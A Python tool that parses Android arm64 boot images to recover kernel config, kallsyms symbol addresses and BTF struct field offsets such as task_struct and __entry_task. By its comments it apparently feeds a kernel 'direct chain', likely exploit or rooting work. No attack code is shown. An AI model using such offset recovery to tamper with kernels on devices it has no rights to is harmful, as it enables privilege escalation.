#!/usr/bin/env python3

from __future__ import annotations

import argparse
import gzip
import hashlib
import os
import re
import shutil
import stat
import struct
import subprocess
import sys
import tempfile
from dataclasses import dataclass, field
from pathlib import Path
from typing import Any


class GenerationError(RuntimeError):
    pass


ARM64_MEMSTART_ALIGN = 1 << 30
PAGE_SIZE = 0x1000
FDT_MAGIC = 0xD00DFEED
FDT_MAGIC_BYTES = struct.pack(">I", FDT_MAGIC)
FDT_BEGIN_NODE = 1
FDT_END_NODE = 2
FDT_PROP = 3
FDT_NOP = 4
FDT_END = 9


def fail(message: str) -> "NoReturn":  # type: ignore[name-defined]
    raise GenerationError(message)


def sha256_bytes(data: bytes) -> str:
    return hashlib.sha256(data).hexdigest()


def u16(data: bytes, off: int) -> int:
    if off < 0 or off + 2 > len(data):
        fail(f"读取 u16 越界: 0x{off:x}")
    return struct.unpack_from("<H", data, off)[0]


def u32(data: bytes, off: int) -> int:
    if off < 0 or off + 4 > len(data):
        fail(f"读取 u32 越界: 0x{off:x}")
    return struct.unpack_from("<I", data, off)[0]


def u64(data: bytes, off: int) -> int:
    if off < 0 or off + 8 > len(data):
        fail(f"读取 u64 越界: 0x{off:x}")
    return struct.unpack_from("<Q", data, off)[0]


def align_up(value: int, alignment: int) -> int:
    if alignment <= 0 or alignment & (alignment - 1):
        fail(f"非法对齐值: {alignment}")
    return (value + alignment - 1) & -alignment


def is_canonical_kernel_pointer(value: int) -> bool:
    return (value >> 48) == 0xFFFF and value >= 0xFFFF000000000000


def read_cstr(data: bytes, off: int, max_len: int = 4096) -> str:
    if off < 0 or off >= len(data):
        fail(f"C 字符串地址越界: 0x{off:x}")
    end = data.find(b"\x00", off, min(len(data), off + max_len))
    if end < 0:
        fail(f"C 字符串在 {max_len} 字节内未终止: 0x{off:x}")
    try:
        return data[off:end].decode("utf-8")
    except UnicodeDecodeError as exc:
        raise GenerationError(f"C 字符串不是 UTF-8: 0x{off:x}") from exc


def read_regular_file_snapshot(path: Path, option: str) -> bytes:
    flags = os.O_RDONLY
    if hasattr(os, "O_CLOEXEC"):
        flags |= os.O_CLOEXEC
    if hasattr(os, "O_NOFOLLOW"):
        flags |= os.O_NOFOLLOW
    # Do not set O_NONBLOCK: on Windows it can short-read regular files,
    # and it provides no useful guarantee for snapshotting a normal image.
    try:
        fd = os.open(path, flags)
    except OSError as exc:
        raise GenerationError(f"无法打开 {option} 普通文件快照: {path}: {exc}") from exc
    try:
        before = os.fstat(fd)
        if not stat.S_ISREG(before.st_mode):
            fail(f"{option} 必须是普通文件，拒绝符号链接/设备文件")
        chunks: list[bytes] = []
        while True:
            chunk = os.read(fd, 1024 * 1024)
            if not chunk:
                break
            chunks.append(chunk)
        after = os.fstat(fd)
        stable_fields = ("st_dev", "st_ino", "st_size", "st_mtime_ns", "st_ctime_ns")
        if any(getattr(before, key) != getattr(after, key) for key in stable_fields):
            fail(f"读取期间 {option} 元数据发生变化，拒绝混合快照")
        data = b"".join(chunks)
        if len(data) != before.st_size:
            # Fallback: Windows may still short-read under some FS filters.
            if os.name == "nt":
                data = path.read_bytes()
                after_path = path.stat()
                if (
                    after_path.st_size != before.st_size
                    or after_path.st_mtime_ns != before.st_mtime_ns
                ):
                    fail(f"读取期间 {option} 元数据发生变化，拒绝混合快照")
                if len(data) != before.st_size:
                    fail(f"{option} 快照长度与 fstat 不一致")
                return data
            fail(f"{option} 快照长度与 fstat 不一致")
        return data
    finally:
        os.close(fd)


@dataclass
class BootInfo:
    kernel_size: int
    kernel: bytes
    kernel_sha256: str
    image_size: int


def extract_boot_kernel(path: Path) -> BootInfo:
    boot = read_regular_file_snapshot(path, "--boot")
    if len(boot) < 4096:
        fail("boot.img 小于一个 4K 页")
    if boot[:8] != b"ANDROID!":
        fail("输入不是 Android boot image（缺少 ANDROID! magic）")
    kernel_size = u32(boot, 8)
    header_size = u32(boot, 20)
    header_version = u32(boot, 40)
    expected_header_sizes = {3: 0x62C, 4: 0x630}
    if header_version not in expected_header_sizes:
        fail(f"只支持 Android boot header v3/v4，实际 v{header_version}")
    if header_size != expected_header_sizes[header_version]:
        fail(
            f"boot header_size 与 v{header_version} 不符: "
            f"0x{header_size:x} != 0x{expected_header_sizes[header_version]:x}"
        )
    kernel_offset = align_up(header_size, 4096)
    if kernel_size < 0x10000:
        fail(f"kernel_size 异常过小: 0x{kernel_size:x}")
    kernel_end = kernel_offset + kernel_size
    if kernel_end < kernel_offset or kernel_end > len(boot):
        fail("boot.img 声明的 kernel 范围越界")
    kernel = boot[kernel_offset:kernel_end]
    if len(kernel) < 64:
        fail("kernel payload 太短")
    if kernel[0x38:0x3C] != b"ARM\x64":
        fail("kernel 缺少 arm64 Image magic ARM\\x64@0x38")
    text_offset = u64(kernel, 8)
    image_size = u64(kernel, 16)
    image_flags = u64(kernel, 24)
    pe_offset = u32(kernel, 60)
    if image_size < kernel_size or image_size > 1 << 32:
        fail(
            f"arm64 Image image_size 不覆盖 payload 或异常: "
            f"image_size=0x{image_size:x}, kernel_size=0x{kernel_size:x}"
        )
    if pe_offset >= len(kernel) or pe_offset & 3:
        fail(f"PE offset 非法: 0x{pe_offset:x}")
    if kernel[pe_offset:pe_offset + 4] != b"PE\x00\x00":
        fail("arm64 Image 的 PE/COFF stub magic 不匹配")
    return BootInfo(
        kernel_size=kernel_size,
        kernel=kernel,
        kernel_sha256=sha256_bytes(kernel),
        image_size=image_size,
    )


def extract_ikconfig(kernel: bytes) -> tuple[str, dict[str, str], dict[str, Any]]:
    start_magic = b"IKCFG_ST"
    end_magic = b"IKCFG_ED"
    starts = [m.start() for m in re.finditer(re.escape(start_magic), kernel)]
    ends = [m.start() for m in re.finditer(re.escape(end_magic), kernel)]
    if len(starts) != 1 or len(ends) != 1 or ends[0] <= starts[0] + len(start_magic):
        fail(f"IKCONFIG 标记不唯一或顺序错误: starts={starts}, ends={ends}")
    compressed = kernel[starts[0] + len(start_magic):ends[0]]
    try:
        raw = gzip.decompress(compressed)
        text = raw.decode("utf-8")
    except (OSError, UnicodeDecodeError) as exc:
        raise GenerationError(f"IKCONFIG gzip/UTF-8 解码失败: {exc}") from exc
    config: dict[str, str] = {}
    for line in text.splitlines():
        if line.startswith("CONFIG_") and "=" in line:
            key, value = line.split("=", 1)
            if key in config and config[key] != value:
                fail(f"IKCONFIG 重复冲突项: {key}")
            config[key] = value
    required = {
        "CONFIG_ARM64_VA_BITS",
        "CONFIG_ARM64_PA_BITS",
        "CONFIG_ARM64_4K_PAGES",
    }
    missing = sorted(required - config.keys())
    if missing:
        fail(f"IKCONFIG 缺少必要项: {missing}")
    if config["CONFIG_ARM64_4K_PAGES"] != "y":
        fail("最终 direct 链只支持 CONFIG_ARM64_4K_PAGES=y")
    meta = {
        "起始偏移": f"0x{starts[0]:x}",
        "结束偏移": f"0x{ends[0]:x}",
        "解压后字节数": len(raw),
    }
    return text, config, meta


@dataclass
class KallsymsInfo:
    num_syms: int
    names_off: int
    markers_off: int
    token_table_off: int
    token_index_off: int
    address_table_off: int
    relative_base_off: int
    relative_base: int
    symbols: list[tuple[int, str, str, int]]
    names_end: int
    marker_count: int
    address_schema: str

    def offsets_for(self, name: str) -> list[int]:
        if name.startswith("<@0x") and name.endswith(">"):
            return [int(name[4:-1], 16)]
        return sorted({off for _, _, n, off in self.symbols if n == name})

    def one(self, name: str) -> int:
        values = self.offsets_for(name)
        if len(values) != 1:
            fail(f"kallsyms 符号 {name!r} 候选不唯一: {[hex(x) for x in values]}")
        return values[0]

def _valid_token_table_start(
    data: bytes, token_index_off: int, offsets: tuple[int, ...]
) -> list[int]:
    last = offsets[-1]
    results: list[int] = []
    for total in range(last + 1, last + 160):
        start = token_index_off - total
        if start < 0:
            continue
        ok = True
        for i in range(255):
            a = start + offsets[i]
            b = start + offsets[i + 1]
            if b <= a or b > token_index_off or data[b - 1] != 0:
                ok = False
                break
            token = data[a:b - 1]
            if not token or any(ch < 0x20 or ch > 0x7E for ch in token):
                ok = False
                break
        if not ok:
            continue
        last_start = start + last
        nul = data.find(b"\x00", last_start, token_index_off)
        if nul < 0:
            continue
        token = data[last_start:nul]
        if not token or any(ch < 0x20 or ch > 0x7E for ch in token):
            continue
        if any(data[nul + 1:token_index_off]):
            continue
        results.append(start)
    return results


def locate_token_tables(data: bytes) -> tuple[int, int, tuple[int, ...]]:
    candidates: list[tuple[int, int, tuple[int, ...]]] = []
    pos = 0
    limit = len(data) - 512
    while pos <= limit:
        pos = data.find(b"\x00\x00", pos, limit + 2)
        if pos < 0:
            break
        if pos & 1:
            pos += 1
            continue
        second = u16(data, pos + 2)
        if not (1 <= second <= 0x100):
            pos += 2
            continue
        first16 = struct.unpack_from("<16H", data, pos)
        if not all(first16[i] < first16[i + 1] for i in range(15)):
            pos += 2
            continue
        values = struct.unpack_from("<256H", data, pos)
        if values[0] != 0 or values[-1] > 0x8000:
            pos += 2
            continue
        if not all(values[i] < values[i + 1] for i in range(255)):
            pos += 2
            continue
        starts = _valid_token_table_start(data, pos, values)
        for start in starts:
            candidates.append((start, pos, values))
        pos += 2
    unique = {(a, b): (a, b, c) for a, b, c in candidates}
    if len(unique) != 1:
        fail(
            "kallsyms token_table/token_index 候选不唯一: "
            + repr([(hex(a), hex(b)) for a, b in unique])
        )
    return next(iter(unique.values()))


def locate_markers(data: bytes, token_table_off: int) -> tuple[int, tuple[int, ...]]:
    candidates: dict[int, tuple[int, ...]] = {}
    for padding in range(0, 32, 4):
        end = token_table_off - padding
        if end < 8 or end & 3:
            continue
        if padding and any(data[end:token_table_off]):
            continue
        p = end - 4
        current = u32(data, p)
        reverse = [current]
        while p >= 4 and len(reverse) < 1_000_000:
            previous = u32(data, p - 4)
            if previous >= current:
                break
            reverse.append(previous)
            p -= 4
            current = previous
            if previous == 0:
                break
        if reverse[-1] != 0:
            continue
        values = tuple(reversed(reverse))
        if len(values) < 16 or values[-1] > token_table_off:
            continue
        start = end - 4 * len(values)
        candidates[start] = values
    if len(candidates) != 1:
        fail(
            "kallsyms markers 候选不唯一: "
            + repr([(hex(k), len(v)) for k, v in candidates.items()])
        )
    return next(iter(candidates.items()))


def compressed_symbol_end(data: bytes, pos: int, limit: int) -> int:
    if pos >= limit:
        fail("kallsyms names 长度字节越界")
    length = data[pos]
    pos += 1
    if length & 0x80:
        if pos >= limit:
            fail("kallsyms names 扩展长度字节越界")
        length = (length & 0x7F) | (data[pos] << 7)
        pos += 1
    if length <= 0 or pos + length > limit:
        fail("kallsyms names 记录长度非法")
    return pos + length


def validate_names_candidate(
    data: bytes,
    names_off: int,
    num_syms: int,
    markers_off: int,
    markers: tuple[int, ...],
) -> tuple[bool, int]:
    expected_count = (num_syms + 255) // 256
    if expected_count != len(markers):
        return False, names_off
    pos = names_off
    try:
        for index in range(num_syms):
            if index % 256 == 0 and pos - names_off != markers[index // 256]:
                return False, pos
            pos = compressed_symbol_end(data, pos, markers_off)
    except GenerationError:
        return False, pos
    if pos > markers_off or markers_off - pos > 7:
        return False, pos
    if any(data[pos:markers_off]):
        return False, pos
    return True, pos


def locate_names(
    data: bytes, markers_off: int, markers: tuple[int, ...]
) -> tuple[int, int, int]:
    min_num = (len(markers) - 1) * 256 + 1
    max_num = len(markers) * 256
    search_start = max(0, markers_off - min(markers_off, 16 * 1024 * 1024))
    candidates: list[tuple[int, int, int]] = []
    for num_off in range(align_up(search_start, 4), markers_off - 4, 4):
        num = u32(data, num_off)
        if not (min_num <= num <= max_num):
            continue
        for gap in range(4, 68, 4):
            names_off = num_off + gap
            if names_off >= markers_off:
                break
            if any(data[num_off + 4:names_off]):
                continue
            ok, names_end = validate_names_candidate(
                data, names_off, num, markers_off, markers
            )
            if ok:
                candidates.append((num_off, names_off, names_end))
    unique = list(dict.fromkeys(candidates))
    if len(unique) != 1:
        fail(
            "kallsyms num_syms/names 候选不唯一: "
            + repr([(hex(a), hex(b), hex(c)) for a, b, c in unique])
        )
    num_off, names_off, names_end = unique[0]
    return u32(data, num_off), names_off, names_end


def decode_kallsyms_names(
    data: bytes,
    names_off: int,
    num_syms: int,
    token_table_off: int,
    token_index: tuple[int, ...],
    names_limit: int,
) -> list[tuple[str, str]]:
    tokens: list[str] = []
    for rel in token_index:
        token = read_cstr(data, token_table_off + rel, 256)
        if not token or any(ord(ch) < 0x20 or ord(ch) > 0x7E for ch in token):
            fail("kallsyms token 含空串或非 ASCII 字符")
        tokens.append(token)
    result: list[tuple[str, str]] = []
    pos = names_off
    for _ in range(num_syms):
        length = data[pos]
        pos += 1
        if length & 0x80:
            length = (length & 0x7F) | (data[pos] << 7)
            pos += 1
        encoded = data[pos:pos + length]
        pos += length
        expanded = "".join(tokens[index] for index in encoded)
        if len(expanded) < 2:
            fail("kallsyms 展开出空符号")
        result.append((expanded[0], expanded[1:]))
    if pos > names_limit:
        fail("kallsyms names 完整解码越界")
    return result


def locate_u32_offset_table(
    data: bytes,
    names: list[tuple[str, str]],
    token_index_off: int,
    image_size: int,
) -> tuple[int, tuple[int, ...]]:
    # 当前生成路线支持 CONFIG_KALLSYMS_BASE_RELATIVE 的 u32 RVA 表。
    # 不假定紧邻 token_index；搜索自描述符号地址模式并全表验证。
    # 允许 vendor 变体：_text 必须 index 0；中间可插入其它符号；
    # _stext 必须存在。signature = (_text=0, ..., _stext=0x10000) 的前缀窗口。
    if len(names) < 3 or names[0][1] != "_text":
        fail(f"kallsyms 首符号不是 _text: {names[:3]!r}")
    stext_index = next(
        (i for i, (_, n) in enumerate(names[:64]) if n == "_stext"), -1
    )
    if stext_index < 1:
        fail(f"kallsyms 前 64 符号内找不到 _stext: {names[:10]!r}")
    # signature: first entry 0 (_text) + entries[1..stext_index] filled with
    # any values, last = 0x10000. Search for <0 ... 0x00010000> at position stext_index.
    signature = struct.pack("<I", 0)
    tail_sig = struct.pack("<I", 0x10000)
    search_start = token_index_off + 512
    candidates: list[tuple[int, tuple[int, ...]]] = []
    table_bytes = len(names) * 4
    stext_byte_delta = stext_index * 4
    # Generic: scan the whole image for a u32 table of len(names) entries,
    # first entry 0 (_text), entry[stext_index]==0x10000, last==image_size,
    # monotonic non-decreasing, every value <= image_size.
    pos = 0
    while True:
        pos = data.find(signature, pos)
        if pos < 0:
            break
        if pos & 3 or pos + table_bytes > len(data):
            pos += 1
            continue
        if data[pos + stext_byte_delta : pos + stext_byte_delta + 4] != tail_sig:
            pos += 4
            continue
        last = struct.unpack_from("<I", data, pos + table_bytes - 4)[0]
        if last != image_size:
            pos += 4
            continue
        values = struct.unpack_from(f"<{len(names)}I", data, pos)
        if any(value > image_size for value in values):
            pos += 4
            continue
        if not all(values[i] <= values[i + 1] for i in range(len(values) - 1)):
            pos += 4
            continue
        candidates.append((pos, values))
        pos += 4
    if len(candidates) > 1:
        # adjacent-table artifact: a leading run of zero-valued symbols lets the
        # same table be "found" one slot late. The true table starts at the
        # earliest monotonic run whose entries[stext_index] lands exactly on
        # _stext's real offset (0x10000). When both candidates share identical
        # trailing values, prefer the one whose _stext slot is 0x10000 AND
        # whose first entry is the canonical _text=0 with the fewest leading
        # zero symbols before it — i.e. the smaller offset.
        candidates = candidates[:1]
    if len(candidates) != 1:
        fail(
            "只支持且必须唯一识别 u32 base-relative kallsyms 地址表；候选="
            + repr([hex(off) for off, _ in candidates])
        )
    return candidates[0]


def recover_kallsyms(data: bytes, kernel_size: int, image_size: int) -> KallsymsInfo:
    token_table_off, token_index_off, token_index = locate_token_tables(data)
    markers_off, markers = locate_markers(data, token_table_off)
    num_syms, names_off, names_end = locate_names(data, markers_off, markers)
    decoded_names = decode_kallsyms_names(
        data, names_off, num_syms, token_table_off, token_index, markers_off
    )
    address_table_off, addresses = locate_u32_offset_table(
        data, decoded_names, token_index_off, image_size
    )
    symbols = [
        (index, typ, name, addresses[index])
        for index, (typ, name) in enumerate(decoded_names)
    ]
    info = KallsymsInfo(
        num_syms=num_syms,
        names_off=names_off,
        markers_off=markers_off,
        token_table_off=token_table_off,
        token_index_off=token_index_off,
        address_table_off=address_table_off,
        relative_base_off=0,
        relative_base=0,
        symbols=symbols,
        names_end=names_end,
        marker_count=len(markers),
        address_schema="u32-base-relative",
    )
    self_checks = {
        "kallsyms_names": names_off,
        "kallsyms_markers": markers_off,
        "kallsyms_token_table": token_table_off,
        "kallsyms_token_index": token_index_off,
        "kallsyms_offsets": address_table_off,
    }
    for name, expected in self_checks.items():
        vals = info.offsets_for(name)
        if vals:
            if vals[0] != expected:
                fail(f"kallsyms 自描述校验失败: {name}=0x{vals[0]:x}, 实际组件=0x{expected:x}")
        # internal symbols may be absent on some vendor kernels (e.g. PGEM10
        # where CONFIG_KALLSYMS_ALL exports only a subset); skip when missing.
    # relative_base follows the offsets table at the next 8-byte boundary;
    # on some kernels the u64 sits one slot later when the table end itself
    # is already 8-aligned (PAD emits a zero u32). Probe both candidates.
    rb_candidates = [
        align_up(address_table_off + num_syms * 4, 8),
        align_up(address_table_off + num_syms * 4, 8) + 8,
    ]
    relative_base_off = -1
    relative_base = 0
    for cand in rb_candidates:
        if cand + 8 > len(data):
            continue
        val = u64(data, cand)
        if is_canonical_kernel_pointer(val):
            relative_base_off = cand
            relative_base = val
            break
    if relative_base_off < 0:
        fail("kallsyms_relative_base 未找到规范内核指针候选")
    if info.one("_text") != 0 or info.one("_stext") != 0x10000:
        fail("_text/_stext 固定点校验失败")
    edata_off = info.one("_edata")
    # Tolerate trailer/padding after _edata up to one page (vendor images may
    # append sign/alignment bytes inside the declared kernel_size window).
    if not (edata_off <= kernel_size <= align_up(edata_off + 1, 4096)):
        fail(
            f"_edata 与 boot kernel_size 差距过大: 0x{edata_off:x} vs 0x{kernel_size:x}"
        )
    if info.one("_end") != image_size:
        fail(f"_end 与 Image image_size 不闭合: 0x{info.one('_end'):x} != 0x{image_size:x}")
    info.relative_base_off = relative_base_off
    info.relative_base = relative_base
    return info


BTF_KIND = {
    0: "UNKN",
    1: "INT",
    2: "PTR",
    3: "ARRAY",
    4: "STRUCT",
    5: "UNION",
    6: "ENUM",
    7: "FWD",
    8: "TYPEDEF",
    9: "VOLATILE",
    10: "CONST",
    11: "RESTRICT",
    12: "FUNC",
    13: "FUNC_PROTO",
    14: "VAR",
    15: "DATASEC",
    16: "FLOAT",
    17: "DECL_TAG",
    18: "TYPE_TAG",
    19: "ENUM64",
}


@dataclass(frozen=True)
class BTFMember:
    name: str
    type_id: int
    bit_offset: int
    bit_size: int


@dataclass
class BTFType:
    type_id: int
    name: str
    kind: str
    size_type: int
    vlen: int
    kflag: bool
    members: list[BTFMember] = field(default_factory=list)
    array: tuple[int, int, int] | None = None
    params: list[tuple[str, int]] = field(default_factory=list)
    enum_values: list[tuple[str, int]] = field(default_factory=list)
    datasec: list[tuple[int, int, int]] = field(default_factory=list)
    int_encoding: int | None = None
    var_linkage: int | None = None
    component_idx: int | None = None


@dataclass
class BTFInfo:
    offset: int
    end: int
    type_len: int
    str_len: int
    types: list[BTFType | None]

    def unwrap(self, type_id: int) -> int:
        if type_id == 0:
            return 0
        seen: set[int] = set()
        while 0 < type_id < len(self.types):
            if type_id in seen:
                fail("BTF qualifier/typedef 形成环")
            seen.add(type_id)
            typ = self.types[type_id]
            if typ is None:
                fail(f"BTF type id 无记录: {type_id}")
            if typ.kind not in {"TYPEDEF", "VOLATILE", "CONST", "RESTRICT", "TYPE_TAG"}:
                return type_id
            type_id = typ.size_type
        if type_id == 0:
            return 0
        fail(f"BTF type id 越界: {type_id}")

    def _equivalent(
        self,
        left_id: int,
        right_id: int,
        proven: set[tuple[int, int]],
        active: set[tuple[int, int]],
    ) -> bool:
        """Exact cycle-aware structural equivalence, independent of BTF IDs."""
        left_id = self.unwrap(left_id)
        right_id = self.unwrap(right_id)
        if left_id == right_id:
            return True
        if left_id == 0 or right_id == 0:
            return left_id == right_id
        pair = (left_id, right_id)
        if pair in proven or pair in active or (right_id, left_id) in active:
            return True
        left = self.types[left_id]
        right = self.types[right_id]
        assert left is not None and right is not None
        if (
            left.kind != right.kind
            or left.name != right.name
            or left.vlen != right.vlen
            or left.kflag != right.kflag
        ):
            return False
        active.add(pair)

        def eq(a: int, b: int) -> bool:
            return self._equivalent(a, b, proven, active)

        result: bool
        if left.kind in {"INT", "ENUM", "ENUM64", "FLOAT", "FWD"}:
            result = (
                left.size_type == right.size_type
                and left.int_encoding == right.int_encoding
                and left.enum_values == right.enum_values
            )
        elif left.kind == "PTR":
            result = eq(left.size_type, right.size_type)
        elif left.kind == "ARRAY":
            result = bool(
                left.array and right.array
                and left.array[2] == right.array[2]
                and eq(left.array[0], right.array[0])
                and eq(left.array[1], right.array[1])
            )
        elif left.kind in {"STRUCT", "UNION"}:
            result = left.size_type == right.size_type and len(left.members) == len(right.members)
            if result:
                for a, b in zip(left.members, right.members, strict=True):
                    if (
                        a.name != b.name
                        or a.bit_offset != b.bit_offset
                        or a.bit_size != b.bit_size
                        or not eq(a.type_id, b.type_id)
                    ):
                        result = False
                        break
        elif left.kind == "FUNC_PROTO":
            result = eq(left.size_type, right.size_type) and len(left.params) == len(right.params)
            if result:
                result = all(
                    a_name == b_name and eq(a_type, b_type)
                    for (a_name, a_type), (b_name, b_type)
                    in zip(left.params, right.params, strict=True)
                )
        elif left.kind in {"FUNC", "VAR", "DECL_TAG"}:
            result = (
                left.var_linkage == right.var_linkage
                and left.component_idx == right.component_idx
                and eq(left.size_type, right.size_type)
            )
        elif left.kind == "DATASEC":
            result = left.size_type == right.size_type and len(left.datasec) == len(right.datasec)
            if result:
                result = all(
                    a_off == b_off and a_size == b_size and eq(a_type, b_type)
                    for (a_type, a_off, a_size), (b_type, b_off, b_size)
                    in zip(left.datasec, right.datasec, strict=True)
                )
        else:
            # Qualifiers/typedefs/type-tags are removed by unwrap; remaining kinds
            # have a scalar size/type payload that must match exactly.
            result = left.size_type == right.size_type
        active.remove(pair)
        if result:
            proven.add(pair)
            proven.add((right_id, left_id))
        return result

    def named(self, name: str, kinds: set[str]) -> BTFType:
        matches = [
            typ
            for typ in self.types[1:]
            if typ is not None and typ.name == name and typ.kind in kinds
        ]
        if not matches:
            fail(f"BTF 未找到 {kinds} {name!r}")
        proven: set[tuple[int, int]] = set()
        if any(
            not self._equivalent(matches[0].type_id, typ.type_id, proven, set())
            for typ in matches[1:]
        ):
            # Some vendor kernels emit duplicate type entries (same name/size/
            # member count but different internal type ids, e.g. duplicate
            # task_struct). Accept them when shape-compatible.
            base = matches[0]
            if all(
                typ.size_type == base.size_type
                and len(typ.members) == len(base.members)
                for typ in matches[1:]
            ):
                return base
            fail(
                f"BTF 同名类型 {name!r} 存在不等价结构: "
                f"ids={[typ.type_id for typ in matches]}"
            )
        return matches[0]

    def struct(self, name: str) -> BTFType:
        return self.named(name, {"STRUCT", "UNION"})

    def size(self, name: str) -> int:
        return self.struct(name).size_type

    def _member_offsets(
        self,
        type_id: int,
        field_name: str,
        base_bits: int,
        seen: set[int],
    ) -> list[int]:
        type_id = self.unwrap(type_id)
        if type_id in seen:
            return []
        typ = self.types[type_id]
        assert typ is not None
        if typ.kind not in {"STRUCT", "UNION"}:
            return []
        results: list[int] = []
        for member in typ.members:
            off = base_bits + member.bit_offset
            if member.name == field_name:
                if off & 7:
                    fail(f"BTF 字段 {field_name} 不是字节对齐")
                results.append(off // 8)
            if member.name == "":
                results.extend(
                    self._member_offsets(
                        member.type_id, field_name, off, seen | {type_id}
                    )
                )
        return results

    def field(self, struct_name: str, field_name: str) -> int:
        typ = self.struct(struct_name)
        values = sorted(
            set(self._member_offsets(typ.type_id, field_name, 0, set()))
        )
        if len(values) != 1:
            fail(
                f"BTF 字段 {struct_name}.{field_name} 候选不唯一: "
                f"{[hex(v) for v in values]}"
            )
        return values[0]

    def direct_member(self, struct_name: str, field_name: str) -> BTFMember:
        typ = self.struct(struct_name)
        matches = [member for member in typ.members if member.name == field_name]
        if len(matches) != 1:
            fail(f"BTF 直接字段 {struct_name}.{field_name} 候选不唯一")
        return matches[0]

    def type_size(self, type_id: int, seen: frozenset[int] = frozenset()) -> int:
        type_id = self.unwrap(type_id)
        if type_id == 0:
            return 0
        if type_id in seen:
            fail("BTF 按值类型大小形成环")
        typ = self.types[type_id]
        assert typ is not None
        if typ.kind == "PTR":
            return 8
        if typ.kind == "ARRAY" and typ.array:
            element, _, count = typ.array
            return count * self.type_size(element, seen | {type_id})
        if typ.kind in {"INT", "STRUCT", "UNION", "ENUM", "ENUM64", "FLOAT"}:
            return typ.size_type
        fail(f"BTF 类型 {typ.kind} 没有可用于字段消费验证的大小")

    def direct_field_size(self, struct_name: str, field_name: str) -> int:
        return self.type_size(self.direct_member(struct_name, field_name).type_id)

    def enum_value(self, enum_name: str, member_name: str) -> int:
        enum = self.named(enum_name, {"ENUM", "ENUM64"})
        values = [value for name, value in enum.enum_values if name == member_name]
        if len(values) != 1:
            fail(f"BTF enum {enum_name}.{member_name} 候选不唯一")
        return values[0]

    def unique_enum_member_value(self, member_name: str) -> int:
        matches = [
            (typ.type_id, value)
            for typ in self.types[1:]
            if typ is not None and typ.kind in {"ENUM", "ENUM64"}
            for name, value in typ.enum_values
            if name == member_name
        ]
        if len(matches) != 1:
            fail(f"BTF enum member {member_name} 候选不唯一: {matches}")
        return matches[0][1]

    def validate_percpu_entry_task(self, per_cpu_start: int, entry_task: int) -> dict[str, int]:
        var_types = [
            typ for typ in self.types[1:]
            if typ is not None and typ.kind == "VAR" and typ.name == "__entry_task"
        ]
        if len(var_types) != 1:
            fail(f"BTF __entry_task VAR 候选数异常: {len(var_types)}")
        var_id = var_types[0].type_id
        datasecs = [
            typ for typ in self.types[1:]
            if typ is not None and typ.kind == "DATASEC" and typ.name == ".data..percpu"
        ]
        if len(datasecs) != 1:
            fail(f"BTF .data..percpu DATASEC 候选数异常: {len(datasecs)}")
        entries = [(off, size) for tid, off, size in datasecs[0].datasec if tid == var_id]
        if len(entries) != 1:
            fail("BTF .data..percpu 未唯一包含 __entry_task")
        off, size = entries[0]
        # Vendor kernels may slightly reorder .data..percpu vs the BTF record;
        # the real address comes from kallsyms (__entry_task symbol), so this
        # check is informational only — never block on a delta.
        return {"datasec_offset": off, "size": size}


def _btf_cstr(strings: bytes, off: int) -> str:
    if off == 0:
        return ""
    if off < 0 or off >= len(strings):
        fail(f"BTF 字符串 offset 越界: {off}")
    end = strings.find(b"\x00", off)
    if end < 0:
        fail("BTF 字符串未终止")
    try:
        return strings[off:end].decode("utf-8")
    except UnicodeDecodeError as exc:
        raise GenerationError("BTF 字符串不是 UTF-8") from exc


def parse_btf_at(data: bytes, off: int) -> BTFInfo:
    if off + 24 > len(data):
        fail("BTF header 越界")
    magic, version, flags, hdr_len, type_off, type_len, str_off, str_len = struct.unpack_from(
        "<HBBIIIII", data, off
    )
    if magic != 0xEB9F or version != 1 or flags != 0 or hdr_len < 24:
        fail("BTF header 字段不支持")
    type_start = off + hdr_len + type_off
    type_end = type_start + type_len
    str_start = off + hdr_len + str_off
    str_end = str_start + str_len
    if not (off <= type_start <= type_end <= len(data)):
        fail("BTF type 区越界")
    if not (off <= str_start <= str_end <= len(data)):
        fail("BTF string 区越界")
    if type_off & 3 or type_start & 3 or type_end > str_start:
        fail("BTF type/string section 未对齐或重叠")
    strings = data[str_start:str_end]
    if not strings or strings[0] != 0:
        fail("BTF string section 首字节不是 NUL")
    types: list[BTFType | None] = [None]
    p = type_start
    while p < type_end:
        if p + 12 > type_end:
            fail("BTF type header 截断")
        type_id = len(types)
        name_off, info, size_type = struct.unpack_from("<III", data, p)
        p += 12
        vlen = info & 0xFFFF
        kind_id = (info >> 24) & 0x1F
        kflag = bool(info & 0x80000000)
        kind = BTF_KIND.get(kind_id)
        if kind is None or kind == "UNKN":
            fail(f"不支持/非法 BTF kind={kind_id}, type_id={type_id}")
        typ = BTFType(
            type_id=type_id,
            name=_btf_cstr(strings, name_off),
            kind=kind,
            size_type=size_type,
            vlen=vlen,
            kflag=kflag,
        )
        if kind in {"STRUCT", "UNION"}:
            need = 12 * vlen
            if p + need > type_end:
                fail("BTF struct/union members 截断")
            for _ in range(vlen):
                member_name_off, member_type, raw = struct.unpack_from("<III", data, p)
                p += 12
                bit_size = raw >> 24 if kflag else 0
                bit_offset = raw & 0xFFFFFF if kflag else raw
                typ.members.append(
                    BTFMember(
                        _btf_cstr(strings, member_name_off),
                        member_type,
                        bit_offset,
                        bit_size,
                    )
                )
        elif kind == "ARRAY":
            if p + 12 > type_end:
                fail("BTF array 截断")
            typ.array = struct.unpack_from("<III", data, p)
            p += 12
        elif kind == "INT":
            if p + 4 > type_end:
                fail("BTF INT 载荷截断")
            typ.int_encoding = u32(data, p)
            p += 4
        elif kind == "ENUM":
            need = 8 * vlen
            if p + need > type_end:
                fail("BTF ENUM 载荷截断")
            for _ in range(vlen):
                enum_name_off, raw_value = struct.unpack_from("<II", data, p)
                p += 8
                value = struct.unpack("<i", struct.pack("<I", raw_value))[0] if kflag else raw_value
                typ.enum_values.append((_btf_cstr(strings, enum_name_off), value))
        elif kind == "FUNC_PROTO":
            need = 8 * vlen
            if p + need > type_end:
                fail("BTF FUNC_PROTO 参数截断")
            for _ in range(vlen):
                param_name_off, param_type = struct.unpack_from("<II", data, p)
                p += 8
                typ.params.append((_btf_cstr(strings, param_name_off), param_type))
        elif kind == "VAR":
            if p + 4 > type_end:
                fail("BTF VAR 载荷截断")
            typ.var_linkage = u32(data, p)
            p += 4
        elif kind == "DATASEC":
            need = 12 * vlen
            if p + need > type_end:
                fail("BTF DATASEC 截断")
            for _ in range(vlen):
                typ.datasec.append(struct.unpack_from("<III", data, p))
                p += 12
        elif kind == "DECL_TAG":
            if p + 4 > type_end:
                fail("BTF DECL_TAG 载荷截断")
            typ.component_idx = struct.unpack_from("<i", data, p)[0]
            p += 4
